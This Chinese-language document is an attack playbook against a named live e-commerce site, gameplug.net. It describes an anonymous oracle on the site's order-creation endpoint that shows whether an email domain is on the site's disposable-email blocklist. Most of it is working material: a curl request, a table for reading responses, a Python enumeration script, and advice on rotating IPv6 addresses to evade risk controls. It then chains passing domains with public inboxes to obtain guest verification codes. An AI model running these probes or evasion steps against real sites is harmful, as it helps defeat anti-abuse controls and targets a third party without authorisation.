# gameplug.net create-stripe-order 邮箱域闸差分 oracle

**适用面**：任何在「下单/支付」路径上先做邮箱域准入（永久邮箱闸 / disposable 黑名单）再做验证码或支付资格校验的电商站。若各层校验各自返回不同文案、且错误未归一化，就形成匿名可用的域名黑名单枚举 oracle。

首发实测目标：`POST /api/orders/create-stripe-order/`（Django REST Framework，Django 5.2.x）。

---

## 0. 前置条件

- **零账号 / 零 Cookie / 零 Token / 零 Turnstile token**。被探测的正是 Turnstile 之前的那一层。
- **出口可切换源地址**：推荐 IPv6（同一 /64 内轮换 /128）。同 IP 高频请求会被风控打出 `132B` 类 blocked 响应，污染读数。
- 本机有代理时 **curl 一律 `--noproxy '*'` 直连**（代理会改变出口与响应形态，本类目标最常见假阴性来源）。
- 桌面 Chrome UA（移动 UA 易被 Cloudflare 单独处理）。
- 一个**真实在售商品**的结构参数（`product_id` / `cw_product_id` / `slug` / `name` / `price` / `region` / `supplier_product_id`），从商品页或商品 API 取。用于让请求通过结构校验；商品不存在时会先被别的分支拒绝，读不到域闸结论。
- 请求间隔 **≥5s**，遇 429/503 冷却 30–60s。一域一发即可，无需重复。

---

## 1. 单发基线（完整请求）

```bash
H=https://gameplug.net
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" \
  -H 'Content-Type: application/json' \
  -H "Origin: $H" -H "Referer: $H/checkout/" \
  -X POST "$H/api/orders/create-stripe-order/" \
  --data-binary @- <<'JSON'
{
  "customer_data": {
    "email": "ctrl1@gmail.com",
    "firstName": "QA",
    "lastName": "Probe",
    "phone": "+12025550143",
    "billingAddress": {"street": "1 Test St", "city": "Testville", "country": "US"}
  },
  "items": [{
    "product_id": "<PRODUCT_UUID>",
    "cw_product_id": "<PRODUCT_UUID>",
    "slug": "<PRODUCT_SLUG>",
    "name": "<PRODUCT_NAME>",
    "quantity": 1,
    "price": "<PRICE>",
    "region": "<REGION>",
    "supplier_product_id": "<SUPPLIER_PRODUCT_ID>"
  }],
  "currency": "EUR",
  "withdrawal_waiver": true,
  "sanctions_ack": true,
  "terms_accepted": true
}
JSON
```

> 只改 `customer_data.email`，其余字段、出口、UA、头全部保持逐字节相同，否则无法归因。

---

## 2. 判读表（判据必须同时看 HTTP 状态码 + 字节数 + 文案）

| HTTP | 长度 | body 关键串 | 含义 | 用途 |
|---|---|---|---|---|
| **403** | **87B** | `"code":"turnstile_required"` / `Please complete the verification and try again.` | **域已过 permanent-email 闸**，请求停在下一层 Turnstile | 该域**可用**（可进入下一阶段） |
| **400** | **76B / 84B** | `Please use a real, permanent email address — your keys are sent there.` | **域被永久邮箱黑名单拒** | 该域**不可用** |
| **403** | **119B** | `Payments are not available for this account. Contact support@<domain> ...` | 第三分支：账户/支付资格不可用（非"域黑名单"） | 该域不适合本通道，换域 |
| 403 | 132B | 风控/blocked 类文案 | **出口被拦，不是域名结论** | 换源地址重测，本条作废 |
| 429 / 503 | — | 限速/维护 | 限速 | 退避 30–60s 后重试 |
| 400 | — | `Enter a valid email address` | 语法层拒绝（尾点、非法字符） | 改写法，不是黑名单命中 |

**判据一句话**：同一订单体下，`403|87B|turnstile_required` = 过闸；`400|84B|permanent-email` = 黑名单；`403|119B|payments_not_available` = 第三分支。

---

## 3. 批量逐域探测脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""逐域探测 create-stripe-order 的 permanent-email 域闸（一域一发，串行 >=5s）"""
import json, time, sys, urllib.request, urllib.error

BASE = "https://gameplug.net"
URL  = BASE + "/api/orders/create-stripe-order/"
UA   = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

BODY = {
    "customer_data": {
        "email": "",
        "firstName": "QA", "lastName": "Probe", "phone": "+12025550143",
        "billingAddress": {"street": "1 Test St", "city": "Testville", "country": "US"},
    },
    "items": [{
        "product_id": "<PRODUCT_UUID>", "cw_product_id": "<PRODUCT_UUID>",
        "slug": "<PRODUCT_SLUG>", "name": "<PRODUCT_NAME>",
        "quantity": 1, "price": "<PRICE>", "region": "<REGION>",
        "supplier_product_id": "<SUPPLIER_PRODUCT_ID>",
    }],
    "currency": "EUR",
    "withdrawal_waiver": True, "sanctions_ack": True, "terms_accepted": True,
}

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连

def probe(email, timeout=30):
    body = json.loads(json.dumps(BODY))
    body["customer_data"]["email"] = email
    req = urllib.request.Request(
        URL, data=json.dumps(body).encode(), method="POST",
        headers={"Content-Type": "application/json", "Origin": BASE,
                 "Referer": BASE + "/checkout/", "User-Agent": UA})
    try:
        r = OPENER.open(req, timeout=timeout)
        status, raw = r.status, r.read()
    except urllib.error.HTTPError as e:
        status, raw = e.code, e.read()
    text = raw.decode("utf-8", "replace")
    n = len(raw)
    if status == 403 and "turnstile_required" in text:
        verdict = "PASS_GATE"
    elif status == 400 and "permanent email address" in text:
        verdict = "DOMAIN_BLOCKED"
    elif status == 403 and "Payments are not available" in text:
        verdict = "PAYMENTS_BRANCH"
    elif status == 403 and n == 132:
        verdict = "EXIT_BLOCKED_ROTATE"
    elif status in (429, 503):
        verdict = "RATE_LIMITED"
    else:
        verdict = "OTHER"
    return status, n, verdict, text.strip()

if __name__ == "__main__":
    # 第 0 步永远先跑两条对照：gmail.com 应 PASS_GATE，fldubai.com 应 DOMAIN_BLOCKED
    for dom in sys.argv[1:]:
        st, n, v, t = probe("probe." + str(int(time.time())) + "@" + dom)
        print(f"{dom}\t{st}|{n}B\t{v}\t{t[:120]}")
        time.sleep(5.2)
```

用法：

```bash
python3 oracle.py gmail.com googlemail.com fldubai.com maildrop.cc example.org
# 输出示例（实测）：
# gmail.com     403|87B   PASS_GATE       {"error":"Please complete the verification and try again.","code":"turnstile_required"}
# fldubai.com   400|84B   DOMAIN_BLOCKED  {"error":"Please use a real, permanent email address — your keys are sent there."}
```

---

## 4. 必做的两向对照（否则结论不可信）

| 对照 | 邮箱域 | 期望 | 不成立的处置 |
|---|---|---|---|
| 阴性（应过闸） | `gmail.com` / `googlemail.com` | `403 / 87B / turnstile_required` | 若也返回 permanent-email，说明端点/文案已变更 → 重新校准，不要继续 |
| 阳性（应被拒） | `fldubai.com`（mail.tm 系）或 `maildrop.cc` | `400 / 76–84B / permanent-email` | 若返回 turnstile_required，说明黑名单已换实现 → 本 oracle 失效 |

只有两向对照同时成立，中间的其它域名读数才有意义。

---

## 5. 该 oracle 的实际用法：为"发码→收码"选域

本 oracle 的价值不是下单（下单仍被 Turnstile 挡），而是**在进入 guest 邮箱验证链之前，先筛出"既能过 permanent-email 闸、又能由自己实时收信"的域**：

```bash
# 用 oracle 判为 PASS_GATE 的域去触发游客验证码
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -H "Origin: https://gameplug.net" \
  -X POST https://gameplug.net/api/orders/guest-email/send-code/ \
  -d '{"email":"<LOCAL>@googlemail.com"}'
# 实测 200 | 48B | {"sent":true,...}；约 6 秒后公共收件箱收到
# "066963 is your Gameplug verification code"
```

判据：oracle 给出 `PASS_GATE` **且** 下游 `send-code` 回 200 **且** 真实收到 6 位码，三者同时成立才算"选域可用"。

**重要边界**：两个端点用的是两套独立判定，结论不可互推。
- `sslip.io` 系在 `guest-email/send-code/` 是 **200 放行**（见同站 guest-email 黑名单绕过条目），但在 `create-stripe-order/` 返回 **403/119B payments_not_available**；
- 反之在 create-stripe-order 过闸的域，send-code 也可能因另一张黑名单被拒。
- 所以：**要打哪个端点，就在哪个端点上做最终确认。**

---

## 6. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 所有域返回同一文案，包括 gmail.com | 端点改版 / 错误已归一化 / WAF 统一改写 | 先跑第 4 节两向对照；不成立即放弃本条 |
| 返回 `403` 且长度 132B 的 blocked 类 | 出口 IP 被风控，**与域名无关** | 换 IPv6 /128 或换出口，本条读数作废 |
| 大量 429 / 503 | 请求过快 | 降到 ≥5s/发；同 IP 一域只发一次 |
| 返回商品相关错误（not found / price mismatch） | 商品参数失效或不匹配 | 从商品页重新取真实的 `product_id/price/region` |
| `400 Enter a valid email address` | 语法层校验（尾点、非法字符） | 改写法；这不是黑名单命中，别计数 |
| 大小写 / 尾点变体读数不稳定 | 域名先归一化或语法层先拒 | 用标准小写形式；变体不作为绕过依据 |

---

## 7. 能力边界（如实说明）

- 成立的部分：**匿名可区分地判定任意邮箱域是否在站内"永久邮箱"黑名单**，并能筛出过闸域；这是信息泄露/选域 oracle，不是下单绕过。
- 不成立的部分：本步骤**不创建订单、不取得支付能力**；请求停在 `turnstile_required`。不要把 `403/87B` 误读为"下单成功"。
- 危害路径是间接的：把"域闸结论"与"收信能力"交叉筛选，可稳定支撑 guest 发码→收码链路（本轮即据此确认 `googlemail` 过闸且公共收件箱可实时取码）。单独看只有 low。
- 若目标改成统一错误文案 / 统一状态码 / 在黑名单判定前先要求验证码，本 oracle 立即失效。